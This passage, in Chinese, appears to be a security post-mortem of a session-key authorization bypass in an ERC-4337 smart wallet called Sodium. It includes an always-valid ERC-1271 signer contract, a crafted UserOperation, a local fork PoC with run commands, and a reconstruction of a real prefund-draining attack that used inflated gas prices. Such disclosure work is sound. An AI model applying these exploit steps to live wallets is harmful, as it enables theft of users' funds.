        abi.decode(result, (bytes32)) ==
            bytes32(IERC1271.isValidSignature.selector)
    );
}
```

如果签名能够恢复出与目标地址相同的地址，验证通过；这通常对应 EOA 签名。如果不能通过该方式验证，函数会把目标地址作为 ERC-1271 合约调用其 `isValidSignature`，并检查返回的 magic value。因此，`signer` 不是“与 EOA 或 ERC-1271 并列的概念”：`signer` 是地址在签名关系中的角色，而 EOA/ERC-1271 描述该地址采用哪种验证机制。

由此，`0x01` 路径建立的关系是：

```text
signer ──签署──> 当前 UserOperation 的 _hash
```

无论 `signer` 是 EOA 还是 ERC-1271 合约，该分支都正确完成了它的局部职责：**验证指定地址是否认可当前 UserOperation 的哈希**。即使某个 ERC-1271 合约对任意输入都返回 magic value，`SignatureChecker` 据此返回 `true` 仍符合这一签名接口的语义——该合约确实声明自己认可这份签名。至于钱包是否信任这个合约地址，并不属于该签名检查所能回答的问题。

在 `0x02` 路径中，`_signature[1:]` 被 ABI 解码为五个字段：

```text
signer
  └── 使用 delegateproof 授权 trustee，授权持续到 delegateExpires

trustee
  └── 使用 signature 签署当前 UserOperation 的 _hash
```

函数先检查 `delegateExpires` 尚未过期，再根据 `trustee` 和 `delegateExpires` 计算委托授权的 `dataHash`：

```solidity
bytes32 dataHash = _hashTypedData(
    keccak256(
        abi.encode(
            _DELEGATE_AURH_TYPEHASH,
            trustee,
            delegateExpires
        )
    )
);
```

随后分别验证两项签名：

```solidity
bool delegateValid = SignatureChecker.isValidSignatureNow(
    signer,
    dataHash,
    delegateproof
);
bool trusteeValid = SignatureChecker.isValidSignatureNow(
    trustee,
    _hash,
    signature
);
valid = delegateValid && trusteeValid;
```

第一项检查证明 `signer` 认可“由 `trustee` 在指定期限内代签”的委托关系；第二项检查证明 `trustee` 认可当前 UserOperation。只有两项检查同时成立，委托签名才有效：

```text
signer ──delegateproof──> trustee
trustee ──signature─────> 当前 UserOperation
```

这里的 `signer` 和 `trustee` 都可能是 EOA，也都可能是 ERC-1271 合约。二者的区别是签名关系中的角色，而不是账户类型：`signer` 是委托授权方，`trustee` 是实际签署当前 UserOperation 的受托方。

因此，两条路径最终返回的 `signer` 含义是一致的：它都是 `_validateSignature` 后续用于进行业务字段绑定的授权主体。区别仅在于，`0x01` 由它直接签署 UserOperation，`0x02` 则由它授权 `trustee` 代签。`checkValidSodiumSignature` 正确完成的局部职责是验证上述直接或委托签名链是否成立。

#### 3.2.3 executeWithSodiumAuthSession分支的验证条件
![executeWithSodiumAuthSession分支的验证条件](picture/3.2.3.png)

通过签名有效性检查后，新增会话密钥分支从 `callData` 读取 `sessionKey`，将其与 `checkValidSodiumSignature` 返回的 `signer` 比较，并结合 `isSafe` 决定是否返回 `validationData == 0`（账户验证成功）：

```solidity
if (methodId == this.executeWithSodiumAuthSession.selector) {
    address sessionKey;
    bytes memory addressBytes = userOp.callData[16:36];
    assembly {
        sessionKey := mload(add(addressBytes, 20))
    }

    bool isSafe = _safeSession.owner == address(0);
    IUserOperationValidator validator = internalReadUserOperationValidator();
    if (!isSafe) {
        isSafe = validator.validateUserOp(userOp) < 2;
    }
    return sessionKey == signer && isSafe ? 0 : 1;
}
```

`sessionKey` 从 `userOp.callData` 编码的 `AddSession` 参数中解析，`signer` 则从 `userOp.signature` 的自定义签名载荷中解析并经过签名验证。`sessionKey == signer` 只完成二者之间的字段绑定，不能证明钱包的 operator 已授权新增该 session key。

该分支的另一个条件是 `isSafe`。对普通、未进入找回流程的钱包，`_safeSession.owner == address(0)`，所以 `isSafe` 直接为 `true`，后续 validator 不会被调用。此时分支只检查上述签名有效性和 `sessionKey == signer` 字段绑定，不检查代表钱包授权有效性的 `_authProof`。

即使 `_safeSession.owner != address(0)`，后备的 `UserOperationValidator` 也不能建立授权关系。反编译显示，它会再次调用该钱包的 `checkValidSodiumSignature`，但不使用返回的 `valid` 布尔值；其实际返回逻辑等价于：

```solidity
(, address signer, ) = account.checkValidSodiumSignature(
    ethSignedUserOpHash,
    userOp.signature
);

return signer == BLOCKED_SIGNER_A || signer == BLOCKED_SIGNER_B ? 2 : 0;
```

`BLOCKED_SIGNER_A`/`BLOCKED_SIGNER_B` 是反编译还原出的两个硬编码地址：`0x828A30Dd05Fe26A7f633B2BceA71DfE10CcFA0a9`、`0x9DBfCcF9e524Bc122c8c56cA8b21787829D40c73`。Sodium 只在 `validator.validateUserOp(userOp) < 2` 时放行。因此，只要 `signer` 不等于这两个硬编码地址，validator 就会返回 `0`。它实际上是一份 `signer` 黑名单，既不验证 operator 是否批准新增该 session key，也不检查 `_authProof`。

所以该分支只完成了签名有效性检查、`sessionKey == signer` 字段绑定和 `isSafe` 策略判断，却没有证明钱包/operator 同意新增该 session key。错误不在于 `checkValidSodiumSignature` 的签名有效性判断，而在于缺少钱包授权有效性时，代码仍把这些条件当成足以令账户验证成功的依据。

#### 3.2.4 _authProof不在 UserOperation 验证链路
![`_authProof` 不在 UserOperation 验证链路](picture/3.2.4.png)

真正能够证明该 `sessionKey` 对应的 `AddSession` 请求已经获得 operator 门限授权的，是 `validateAddSessionProof` 中验证的 `_authProof`。它出现在业务执行函数里：

```text
executeWithSodiumAuthSession
    ↓
validateAddSessionProof(_authProof)
    ↓
确认本次 AddSession 请求已获 operator 加权门限授权
    ↓
写入 session
```

而 `validateUserOp` 实际走的是：

```text
checkValidSodiumSignature
    ↓
签名有效性：
    0x01：signer 认可当前 userOpHash
    0x02：signer 授权 trustee，
          且 trustee 认可当前 userOpHash
    ↓
sessionKey == signer
    ↓
证明待新增 sessionKey 与上述签名主体一致
    ↓
未检查 _authProof
    ↓
未证明钱包/operator 授权新增该 sessionKey
    ↓
仍返回 validationData == 0
```

这种安排可能源于如下职责划分：账户验证阶段先检查新 session key 一侧的签名有效性，执行阶段再验证 operator 的 `_authProof`，只有 proof 有效才把 session 写入存储。从单独保护“新增 session 状态”来看，执行函数中的 `validateAddSessionProof` 确实可以阻止无授权 session 被真正登记。

但 Sodium 的账户验证并非没有副作用。`validateUserOp` 从 `_validateSignature` 取得 `validationData` 后，没有先判断其值，而是继续执行 `_payPrefund` 和 `_approvePaymasterToken`；如果最终返回 `1`，EntryPoint 随后会以 `AA24` 回滚整笔交易。漏洞场景中，`_validateSignature` 在尚未检查 `_authProof` 时返回 `0`，EntryPoint 因而把该 UserOperation 视为账户验证成功。之后即使业务执行因无效 proof 或 `callGasLimit == 0` 失败，也不能把已经返回的 `validationData == 0` 追溯改为账户验证失败，并且验证阶段产生的 prefund 支付、gas 结算或代币 allowance 可能继续生效。

允许 `sessionKey` 是 ERC-1271 合约并不会妨碍 `_authProof` 在验证阶段被检查。`validateAddSessionProof` 验证的是 operator 是否批准特定的 `(sessionKey, sessionUniqueId, sessionExpires)`，其中 `sessionKey` 只是一个地址字段；该地址是 EOA 还是合约，不影响 operator 门限证明的验证。

因此，问题不是开发者无法在验证阶段处理合约 signer，而是现有阶段划分只保护了“session 最终是否写入”，没有保护“账户是否应当向 EntryPoint 返回 `validationData == 0`”。对于一个会在验证阶段支付 prefund 或创建代币授权的账户，operator 对本次 `AddSession` 的授权必须在 `_validateSignature` 返回账户验证成功之前成为决定性条件。

### 3.3 漏洞根因

3.2 已经分别说明了各项检查的作用：`checkValidSodiumSignature` 验证指定地址是否认可当前 UserOperation，`sessionKey == signer` 将该签名主体绑定到待新增的密钥，`isSafe` 只是恢复状态或外部风控策略的放行条件；真正用于证明本次 `AddSession` 已获得既有授权体系批准的，则是 `_authProof` 中的 operator 门限签名。

根因可以概括为：

> Sodium 正确验证了待新增 session key 对当前 UserOperation 的认可，却在返回账户验证成功之前，没有确认钱包配置的 operator 授权体系已经批准新增这把密钥。

具体来说，“签名有效性 + `sessionKey == signer`”只能证明待新增密钥的控制者认可当前请求，`isSafe` 也只是一项策略条件。三者都不能建立该密钥与钱包既有信任根之间的授权关系。然而，`_validateSignature` 将这些条件作为返回 `validationData == 0` 的充分条件，而真正能够建立该授权关系的 `_authProof` 直到 `executeWithSodiumAuthSession` 的执行阶段才被检查。

因此，攻击者可以使用自己控制的密钥使账户验证成功，而无须先获得 operator 门限授权。账户验证成功后，钱包已经可能承担 prefund、gas 结算或产生代币 allowance；后续业务执行即使因 `_authProof` 无效或 gas 不足而失败，也不能将此前的账户验证结果追溯改为失败。

这不是 ECDSA、ERC-1271 或 MPC 被破解，也不是 `checkValidSodiumSignature` 认错了签名主体，而是 Sodium 错误地把新密钥的控制证明作为账户验证成功的充分依据，并将来自既有信任根的授权检查推迟到了执行阶段。

### 3.4 为什么攻击者可以绕过正常权限

攻击者无需经过官方 SDK，可以直接构造 UserOperation。具体做法是先部署一个 ERC-1271 合约，使 `isValidSignature` 对任意哈希和签名字节都恒定返回 magic value `0x1626ba7e`。随后：

1. 把该合约地址写入 `{0x01}{signer}{signature}` 中的 `signer`；
2. `SignatureChecker` 调用攻击者合约，攻击者合约返回有效；
3. 把同一地址写入 `AddSession.sessionKey`；
4. `sessionKey == signer` 成立；
5. 对从未走过账户找回流程的钱包，`_safeSession.owner == address(0)`，所以 `isSafe == true`；
6. `_validateSignature` 返回 `validationData == 0`，EntryPoint 将其解释为账户验证成功。

在这个过程中，攻击者只需控制自己提供的待新增 session key，不需要钱包用户的私钥，不需要一把已经获得钱包授权的 session key，更不需要 operator 达到门限的 `_authProof`。正常权限体系没有被“攻破”，而是没有在账户返回 `validationData == 0` 前成为必要条件。

攻击合约所需的 ERC-1271 行为极小：`SignatureChecker` 只要求被调用地址返回标准 magic value。下例是概念等价的最小实现，用于说明为何“攻击者自选的合约认可签名”不构成钱包授权证明：


```solidity
contract AlwaysValid1271 {
    bytes4 internal constant MAGICVALUE = 0x1626ba7e;

    function isValidSignature(bytes32, bytes calldata)
        external
        pure
        returns (bytes4)
    {
        return MAGICVALUE;
    }
}
```

### 3.5 从代码漏洞到可利用条件

仅有错误的返回值还不足以造成损失。漏洞转化为可利用攻击，还依赖以下条件：

1. `EntryPoint.handleOps` 可由任何地址调用，且 `beneficiary` 可由调用者指定。
2. EntryPoint 信任账户返回的 `validationData`；返回 `0` 后不会触发 `AA24 signature error`。
3. Sodium 在验证阶段执行 `_payPrefund(missingAccountFunds)`，会真实转移原生 ETH。
4. Sodium 还执行 `_approvePaymasterToken(userOp)`，可能产生持久 ERC-20 allowance。
5. 验证和执行是独立阶段；验证已通过时，执行阶段失败不会撤销合法结算和已落地副作用。
6. 攻击者可控制 gas 参数、`paymasterAndData`、`callData` 和签名封装。

因此，同一个钱包授权绕过漏洞可以连接到两条不同的资产出口：标准 ERC-4337 prefund 结算，以及 Sodium 自定义的 Paymaster 代币授权。

Sodium 并不覆盖 `_payPrefund`，只在 `validateUserOp` 中调用它。`missingAccountFunds` 是 EntryPoint 算出的押金差额；账户收到后会立刻把等额原生 ETH 转给 EntryPoint。

```solidity
function validateUserOp(
    UserOperation calldata userOp,
    bytes32 userOpHash,
    uint256 missingAccountFunds
) external virtual override returns (uint256 validationData) {
    _requireFromEntryPoint();
    validationData = _validateSignature(userOp, userOpHash);
    _validateNonce(userOp.nonce);
    _payPrefund(missingAccountFunds);
    _approvePaymasterToken(userOp);
}
```

转账实现来自继承的 `BaseAccount`：

```solidity
function _payPrefund(uint256 missingAccountFunds) internal virtual {
    if (missingAccountFunds != 0) {
        (bool success, ) = payable(msg.sender).call{
            value: missingAccountFunds,
            gas: type(uint256).max
        }("");
        success; // 由 EntryPoint 后续检查 deposit 是否足额
    }
}
```

## 4. 本地 fork PoC 复现

Foundry fork 固定在主攻击交易 [`0x738995...6d7bc1`](https://arbiscan.io/tx/0x738995176c3bbd22f8deabd7a1e6b89a044231781b39aa2f350897535e6d7bc1) 的前一块 Arbitrum `483046804`，对即将被命中的真实钱包构造一条恶意 UserOperation：伪造 ERC-1271 signer 被接受，业务执行失败，session key 不会被登记，但受害者 ETH / deposit 仍会减少，beneficiary 仍会收到结算。可运行的 Foundry 工程在 [`poc/`](poc/)（[`foundry.toml`](poc/foundry.toml)、[`remappings.txt`](poc/remappings.txt) 指向同目录下的 [`sodium/`](sodium/)）。主测文件为 [`poc/test/SodiumPrefundDrain.t.sol`](poc/test/SodiumPrefundDrain.t.sol)。下面的命令在 `poc/` 中执行。


### 4.1 PoC 复现目标与环境


| 项 | 值 |
| --- | --- |
| Fork 区块 | `483046804`（攻击交易所在块 `483046805` 的前一块） |
| 目标钱包 | `0x65DE72bD1897B017C91f41c86de2B15873320804`（链上第一条受害钱包） |
| `Sodium.sol`（实现合约） | `0xb5BC46dF04dEe31D219E7664122e29EEd9506b8b` |
| EntryPoint | `0x5FF137D4b0FDCD49DcA30c7CF57E578a026d2789` |
| 测试文件 | [`poc/test/SodiumPrefundDrain.t.sol`](poc/test/SodiumPrefundDrain.t.sol) |
| 辅助合约 | [`poc/src/PoCHelpers.sol`](poc/src/PoCHelpers.sol)（`AlwaysValid1271` / `Rejecting1271`） |

边界：

- 不向真实 Arbitrum 广播任何交易；所有写入仅发生在本地 Anvil fork overlay。
- 不替换、不重新部署 EntryPoint、Sodium 实现、代理或 SodiumAuth。
- 仅本地部署 `AlwaysValid1271` / `Rejecting1271` 辅助合约。
- 不批量操作 300 个钱包；只复现单个已有钱包的一条 UserOperation。
- 主路径不改写受害者余额，以保留“攻击前真实状态”。定量对照测试因本地 cold fork 的 verificationGas 更高，才另行补足余额。

需要 archive RPC，才能读到历史块 `483046804` 的代码与存储：

```bash
# 终端 A：fork 攻击前一块
cd poc
export ARBITRUM_RPC_URL='https://你的-archive-rpc'
anvil \
  --fork-url "$ARBITRUM_RPC_URL" \
  --fork-block-number 483046804 \
  --chain-id 31337 \
  --host 127.0.0.1 \
  --port 8545

# 终端 B：跑 PoC
cd poc
export FORK_URL='http://127.0.0.1:8545'
forge test \
  --fork-url "$FORK_URL" \
  --match-path test/SodiumPrefundDrain.t.sol \
  --match-test test_PoC_ForkedArbitrumPrefundSettlement \
  -vvvv
```

预期区块号为 `483046804`；`31337` 是本地 fork 的链 ID。主测结果为 `[PASS] test_PoC_ForkedArbitrumPrefundSettlement`。攻击之后漏洞是否仍在，见第 6 章的最新快照 fork，不在本章范围内。


### 4.2 构造恶意 ERC-1271 signer

PoC 本地部署 `AlwaysValid1271`：对任意消息、任意签名字节恒返回 ERC-1271 magic value `0x1626ba7e`。它对应真实攻击中合约 B 的签名接口，但地址、代码和后续驱动逻辑都不是链上那份自毁合约。

```solidity
contract AlwaysValid1271 is IERC1271 {
    bytes4 internal constant MAGICVALUE = 0x1626ba7e;

    function isValidSignature(bytes32, bytes calldata)
        external
        pure
        override
        returns (bytes4)
    {
        return MAGICVALUE;
    }
}
```

对照合约 `Rejecting1271` 恒返回 `0xffffffff`，用于第 4.6 节证明：并不是“随便传一个合约地址都能过”，返回 `0` 才是副作用能够保留的必要条件。


### 4.3 构造恶意 UserOperation

PoC 直接调用 fork 上的真实 `EntryPoint.handleOps`，不经过 Bundler 或 SDK。`sender` 指向同一受害钱包，`signer == AddSession.sessionKey ==` 本地恶意合约，`_authProof` 传入单字节占位值 `hex"00"`（不构成任何有效 proof），`callGasLimit = 0`，`paymasterAndData` 为空。本地参数则刻意不同于链上样例：单价固定为 `1 gwei`，避免一次抽干 fork 余额。

```solidity
UserOperation({
    sender: victim,                 // 0x65DE72bD...20804
    nonce: entryPoint.getNonce(victim, 0),  // 攻击前为 176
    initCode: hex"",
    callData: abi.encodeWithSelector(
        Sodium.executeWithSodiumAuthSession.selector,
        AddSession({
            sessionKey: address(evilSigner),
            sessionUniqueId: 0x11223344,
            sessionExpires: uint64(block.timestamp + 1 days)
        }),
        hex"00",                    // _authProof（占位单字节，非空，同样不是有效 proof）
        new Transaction[](0)
    ),
    callGasLimit: 0,
    verificationGasLimit: 300_000,
    preVerificationGas: 100_000,
    maxFeePerGas: 1 gwei,
    maxPriorityFeePerGas: 1 gwei,
    paymasterAndData: hex"",
    signature: abi.encodePacked(bytes1(0x01), address(evilSigner), bytes1(0x00))
});
// handleOps([op], payable(0xBEEF))
```

与 7 月 12 日攻击相比，这是同构复现，不是字节级复刻：

| 项 | 7 月 12 日链上样例 | 本地 PoC |
| --- | --- | --- |
| 受害钱包 | `0x65de...0804` | 同一地址 |
| `nonce` | `176` | `getNonce(victim, 0)`，攻击前为 `176` |
| signer / sessionKey | 自毁合约 B | 本地 `AlwaysValid1271` |
| `maxFeePerGas` | `4,061.50257806 gwei` | `1 gwei`（故意压低） |
| `verificationGasLimit` | `33,550` | `300,000` |
| 签名封装 | 53 字节（尾部 `bytes32(0)`） | `0x01 \|\| signer \|\| 0x00` |
| 目的 | 按可抽取余额抽干 | 用可控单价证明结算路径 |


### 4.4 验证绕过与 EntryPoint 结算

恶意操作进入 Sodium 后，流程与真实攻击相同：

1. `checkValidSodiumSignature` 从签名封装中读取攻击者填写的 `signer`。
2. `SignatureChecker` 调用该 signer 的 ERC-1271 接口，得到 `0x1626ba7e`。
3. `_validateSignature` 从 `callData` 中读取攻击者填写的 `sessionKey`；二者相同且默认 `isSafe == true`，于是返回 `validationData == 0`。
4. `_authProof` 尚未验证，EntryPoint 却已把该结果当作账户验证成功。
5. 验证阶段支付 prefund；执行阶段因 `callGasLimit = 0` 立即失败，伪造 session 不会被写入。

在攻击前 fork 上，主测 `test_PoC_ForkedArbitrumPrefundSettlement` 的实测结果为：

```text
AlwaysValid1271::isValidSignature(...) → 0x1626ba7e
Sodium.validateUserOp(...) → validationData == 0
victim 补缴 prefund（fallback{value: 3.953e14} + Deposited）
innerHandleOp → executeWithSodiumAuthSession → OutOfGas
UserOperationEvent(..., success: false, actualGasCost: 1.401e14)
_compensate(0xBEEF)：fallback{value: 140122000000000}
getNonce: 176 → 177
isSessionOwner(AlwaysValid1271) == false
```

| 读数 | 值 (wei) | 约合 ETH |
| --- | --- | --- |
| `victimDepositBefore` | `4_635_700_000_000` | `4.6357e-6` |
| `requiredPrefund` | `400_000_000_000_000` | `0.4` |
| `actualGasUsed` | `140_122` | — |
| `actualGasCost`（付给 `0xBEEF`） | `140_122_000_000_000` | `0.140122` |
| `victimDepositAfter`（未用 prefund 退回 deposit） | `259_878_000_000_000` | `0.259878` |

单价是本地选择的 `1 gwei`，因此绝对金额远小于 5.1 中该钱包被抽走的约 `0.539774 ETH`；需要固化的是同一条机制：验证已通过、执行已失败、资金仍已结算。总资产（原生 ETH + EntryPoint deposit）净减少等于 `actualGasCost`。


### 4.5 PoC 关键断言和运行结果

gas 路径测试把上述结果写成可执行断言：业务事件失败、伪造 session 未登记，但受害者总余额下降且 beneficiary 收到结算。

```solidity
entryPoint.handleOps(ops, payable(BENEFICIARY));

require(nonceAfter == nonceBefore + 1, "nonce did not advance");
require(_userOpSuccessFromLogs() == false, "execution should fail");
require(
    victimEthAfter + victimDepositAfter <
        victimEthBefore + victimDepositBefore,
    "victim did not pay prefund"
);
require(beneficiaryAfter > beneficiaryBefore, "no gas settlement");
require(!sessionExists, "session should not be added");
```

同一文件中还有定量对照：`test_QuantitativePrefundSettlementAccounting` 换用攻击同款单价 `4,061,502,578,060 wei`。本地 cold fork 用链上的 `verificationGasLimit = 33,550` 会触发 `AA40`，因此测试将其抬到 `80,000`，并 `vm.deal` 补足超出原余额的 prefund。该测试不要求合约 B 的地址，只验证事件成本、beneficiary 实收、受害钱包总损失三者逐 wei 相等，且 `actualGasUsed` 与链上 `132,900` 同量级。

| 测试 | 含义 |
| --- | --- |
| `test_PoC_ForkedArbitrumPrefundSettlement` | 攻击前真实余额上，`1 gwei` 复现「假签名过验证 → 执行失败 → gas 仍被结算」 |
| `test_QuantitativePrefundSettlementAccounting` | 攻击同款单价下，结算会计闭合 |
| `test_Control_Rejecting1271_RevertsWithAA24` | 拒绝签名 → `handleOps` 以 `AA24` 失败，beneficiary 与 nonce 不变 |


### 4.6 对照测试：无效签名触发 AA24

相应的对照测试使用拒绝签名的 ERC-1271 合约。Sodium 此时返回 `1`，EntryPoint 触发 `AA24 signature error` 并回滚整笔交易；beneficiary 余额和 nonce 均不变化。

```solidity
try entryPoint.handleOps(ops, payable(BENEFICIARY)) {
    revert("expected handleOps to revert");
} catch (bytes memory reason) {
    require(_bytesContainsAa24(reason), "expected AA24 signature error");
}
require(BENEFICIARY.balance == beneficiaryBefore);
require(entryPoint.getNonce(victim, 0) == nonceBefore);
```

因此，第 3 章指出的错误返回值不是纸面问题：只有返回 `0`，验证阶段的 prefund 和 gas 结算才会保留。


## 5. 真实攻击事件


### 5.1 2026-07-12 gas 押金批量洗劫

主攻击交易
[`0x738995...6d7bc1`](https://arbiscan.io/tx/0x738995176c3bbd22f8deabd7a1e6b89a044231781b39aa2f350897535e6d7bc1)
由 EOA `0x7bD736631Afbe1d3795a94F60574f7fA0aE89347` 发起。攻击者创建合约 A，A 在同一交易内创建并调用合约 B，B 对每个目标单独调用公开的 `EntryPoint.handleOps`。全部 300 条 `UserOperationEvent` 均为 `success = false`，但 `actualGasCost` 总和为 **11.761122296529424 ETH**。

![gas 押金批量洗劫](picture/5.1.png)


#### 5.1.1 攻击前提

在 3.5 给出的一般可利用条件基础上，构造这次 gas 押金洗劫还需要：

- 目标是 Sodium 钱包用户；
- 目标钱包 nonce 可被正确填写；
- 默认安全状态或外部 validator 的结果能使 `isSafe` 通过；
- 攻击者能部署恒返回 ERC-1271 magic value 的合约；
- 钱包持有原生 ETH 或 EntryPoint deposit。


#### 5.1.2 攻击合约 A / B

攻击者用一笔“合约创建”交易启动两级自毁合约链：

- **合约 A**（启动器，[`0xDdF10e090791369024Cfa51C3dF1192bfeda3EAe`](https://arbiscan.io/address/0xDdF10e090791369024Cfa51C3dF1192bfeda3EAe)）：`CREATE` 合约 B、触发它，然后自毁。
- **合约 B**（`0xfC99FA4b30bDB2E3da90706882A24759307b0343`）：实现恒返回 magic value 的 `isValidSignature`，并在 `fallback()` 中循环硬编码的目标钱包，逐个构造未经钱包授权的恶意 `UserOperation`，每个目标单独调用一次 `handleOps([userOp], beneficiary=B)`。

两份合约均在交易结束时 `SELFDESTRUCT`。根据 EIP-6780，交易内创建又自毁的合约会被完全清空代码，因此链上查不到“已验证源码”；分析依赖交易永久保留的原始创建字节码，并通过 `pyevmasm` 反汇编还原。B 对每个目标**单独**调用一次 `handleOps([userOp], beneficiary=B)`，而不是把 300 个 UserOperation 一次性放进同一个 `ops` 数组。


#### 5.1.3 真实 UserOperation 构造

下表是 B 针对第一个受害钱包 `0x65de72bd1897b017c91f41c86de2b15873320804` 构造的一条真实
UserOperation。`nonce` 和结算结果来自该笔交易的 `UserOperationEvent`；固定结构、`callData` 和 gas
限额来自本地保存的 B 运行时代码。`maxFeePerGas` 是该受害者这一条操作的实际价格，不能误写成全部 300 条操作的统一常数。

| 字段 | 该 UserOperation 的实际值 |
|---|---|
| `sender` | `0x65de72bd1897b017c91f41c86de2b15873320804`（受害 Sodium Proxy） |
| `nonce` | `176` |
| `initCode` | `0x`（账户已部署） |
| `callData` | `executeWithSodiumAuthSession`，selector `0x28f8aa4d`；`AddSession.sessionKey = 0xfC99FA4b30bDB2E3da90706882A24759307b0343`；`sessionUniqueId = 0x11111111`；`sessionExpires = 1783939084`（区块时间戳 `1783852684 + 86400`）；`_authProof = 0x`；`Transaction[] = []` |
| `callGasLimit` | `0` |
| `verificationGasLimit` | `33,550` |
| `preVerificationGas` | `100,000` |
| `maxFeePerGas` | `4,061,502,578,060 wei`（`4,061.50257806 gwei`） |
| `maxPriorityFeePerGas` | `4,061,502,578,060 wei`（与 `maxFeePerGas` 相等） |
| `paymasterAndData` | `0x` |
| `signature` | `0x01 || 0xfC99FA4b30bDB2E3da90706882A24759307b0343 || bytes32(0)`，共 53 字节；类型 `0x01`、`signer = B`、尾部 32 字节为零。B 的 `isValidSignature` 不读取这些字节 |
| `beneficiary`（`handleOps` 参数，不属于 UserOperation） | `0xfC99FA4b30bDB2E3da90706882A24759307b0343` |

对应结构可写成：

```solidity
UserOperation({
    sender: 0x65de72bd1897b017c91f41c86de2b15873320804,
    nonce: 176,
    initCode: hex"",
    callData: hex"28f8aa4d" /* executeWithSodiumAuthSession(
        AddSession({
            sessionKey: 0xfC99FA4b30bDB2E3da90706882A24759307b0343,
            sessionUniqueId: 0x11111111,
            sessionExpires: 1783939084
        }),
        hex"",          // _authProof
        new Transaction[](0)
    ) */,
    callGasLimit: 0,
    verificationGasLimit: 33550,
    preVerificationGas: 100000,
    maxFeePerGas: 4061502578060,
    maxPriorityFeePerGas: 4061502578060,
    paymasterAndData: hex"",
    signature: abi.encodePacked(
        bytes1(0x01),
        address(0xfC99FA4b30bDB2E3da90706882A24759307b0343),
        bytes32(0)
    )
});
// handleOps([op], payable(0xfC99FA4b30bDB2E3da90706882A24759307b0343))
```

攻击者让 `sender` 指向受害钱包，同时使 `signer == AddSession.sessionKey == B`。B 的
`isValidSignature` 对任意输入恒返回 ERC-1271 magic value `0x1626ba7e`；但 B 只是本次
UserOperation 的 signer，并非受害钱包已经授权的 session key。

该操作的链上结果为 `success = false`、`actualGasUsed = 132,900`、
`actualGasCost = 539,773,692,624,174,000 wei`（约 `0.539774 ETH`）。二者满足：

```text
132,900 × 4,061,502,578,060
= 539,773,692,624,174,000 wei
```

`maxFeePerGas` 不是全部 300 条操作共用的常数。B 会按该钱包可抽取的 ETH / deposit 计算单价；本条是第一个目标的实际取值。限额字段则是写死的：`callGasLimit = 0`、`verificationGasLimit = 33,550`、`preVerificationGas = 100,000`。


#### 5.1.4 签名与验证绕过

恶意操作进入 Sodium 后，流程是：

1. `checkValidSodiumSignature` 从签名封装中读取攻击者填写的 `signer`。
2. `SignatureChecker` 调用该 signer 的 ERC-1271 接口。
3. 恶意合约恒返回 `0x1626ba7e`，使 `valid == true`。
4. `_validateSignature` 从 `callData` 中读取攻击者填写的 `sessionKey`。
5. 两个地址相同且默认 `isSafe == true`，所以 `_validateSignature` 返回 `validationData == 0`（账户验证成功）。
6. `_authProof` 尚未验证，EntryPoint 却已得到 `validationData == 0` 所表示的账户验证成功结果。

ERC-4337 v0.6 中的回滚阀门如下：

```solidity
function _validateAccountAndPaymasterValidationData(...) internal view {
    (address aggregator, bool outOfTimeRange) = _getValidationData(validationData);
    if (expectedAggregator != aggregator) {
        revert FailedOp(opIndex, "AA24 signature error");
    }
    ...
}
```

若 Sodium 返回 `1`，EntryPoint 会触发 `AA24` 并回滚整笔交易，包括此前验证调用中的状态变化。但漏洞让 Sodium 返回 `0`，因此该回滚阀门不会触发。第 4.6 节用拒绝签名的对照测试独立验证这一点。


#### 5.1.5 EntryPoint prefund 与 gas 结算

EntryPoint 把恶意操作当作账户验证成功（`validationData == 0`）的正常操作，继续计算和收取 prefund，再进入执行阶段。其结算关系可简化为：

```solidity
requiredPrefund =
    (callGasLimit + verificationGasLimit + preVerificationGas)
    * maxFeePerGas

missingAccountFunds = requiredPrefund - 账户已有 deposit 余额
// 验证阶段：钱包向 EntryPoint 补足 missingAccountFunds

actualGasCost =
    (验证阶段实测 gas + preVerificationGas 声明值 + 执行阶段实测 gas)
    * gasPrice

refund = requiredPrefund - actualGasCost
beneficiary 收到 = actualGasCost
```

代入上表第一条真实 UserOperation：

```text
requiredPrefund
    = (0 + 33,550 + 100,000) × 4,061,502,578,060
    = 542,413,669,299,913,000 wei ≈ 0.542414 ETH

actualGasCost
    = 132,900 × 4,061,502,578,060
    = 539,773,692,624,174,000 wei ≈ 0.539774 ETH

refund ≈ 0.002640 ETH   // 记回受害钱包在 EntryPoint 中的 deposit
beneficiary（合约 B）收到 = 0.539774 ETH
```

攻击者能够利用三个由发起方声明的字段：

- 当 `maxFeePerGas == maxPriorityFeePerGas` 时，系统按旧式固定定价处理，不受真实 base fee 封顶，可将单价提高到远超网络市场价；
- `preVerificationGas` 无法完全通过 `gasleft()` 实测，只能依赖调用方估算；
- `callGasLimit` 可设为 `0`，使业务执行立即 out-of-gas，但不否定此前的账户验证成功结果和费用结算。

正常 Arbitrum gas price 约为 0.01～0.1 gwei；若按约 0.05 gwei 计算，同样 `132,900` gas 仅值约 `0.0000066 ETH`。本条攻击单价被放大约 8 万倍。


#### 5.1.6 业务执行失败但资产仍流出

“最终执行”必须区分两个阶段：

**账户验证阶段已真实发生的行为：**

- `_payPrefund(missingAccountFunds)` 向 EntryPoint 补足押金；
- nonce 校验及相关验证状态处理；
- EntryPoint 依据 `validationData == 0` 所表示的账户验证成功结果，向 `beneficiary`（合约 B）结算实际 gas 成本。
- 7 月 12 日主交易的 `paymasterAndData` 为空，因此 `_approvePaymasterToken` 直接返回，没有产生代币授权。该函数是次日 Lumi Finance 事件的资产出口，见 5.2。

**业务执行阶段尝试发生的行为：**

- EntryPoint 尝试按 `callData` 调用 `executeWithSodiumAuthSession`；
- 只有进入该函数体后，代码才会运行 `validateAddSessionProof` 并校验 `_authProof`；
- 当 `callGasLimit = 0` 时，该调用立即失败，session key 并未真正登记。

因此，“执行失败”不等于“什么都没发生”。它只表示业务执行阶段失败；验证阶段已经发生的 prefund 和 gas 结算仍然真实存在。若账户验证最终被 EntryPoint 判为无效并触发整笔交易回滚，这些副作用才会一并撤销；本案正是通过返回 `0` 避开了该回滚。


#### 5.1.7 完整链上攻击链

主交易中的完整攻击链如下：

1. 攻击者 EOA 创建合约 A；A 创建合约 B。B 同时充当恒返回有效值的 ERC-1271 signer 和攻击驱动器。
2. B 为每个目标 Sodium 钱包读取并填写正确 nonce。
3. B 构造 `executeWithSodiumAuthSession` 调用，使 `sessionKey == signer == B`，并附上空 `_authProof`。
4. B 对每个目标按可抽取余额选择 gas 价格；本例同时填入高 `maxFeePerGas` 与等值 `maxPriorityFeePerGas`，`callGasLimit = 0`，且不使用 Paymaster。
5. B 单独调用公开的 `EntryPoint.handleOps([userOp], beneficiary=B)`。
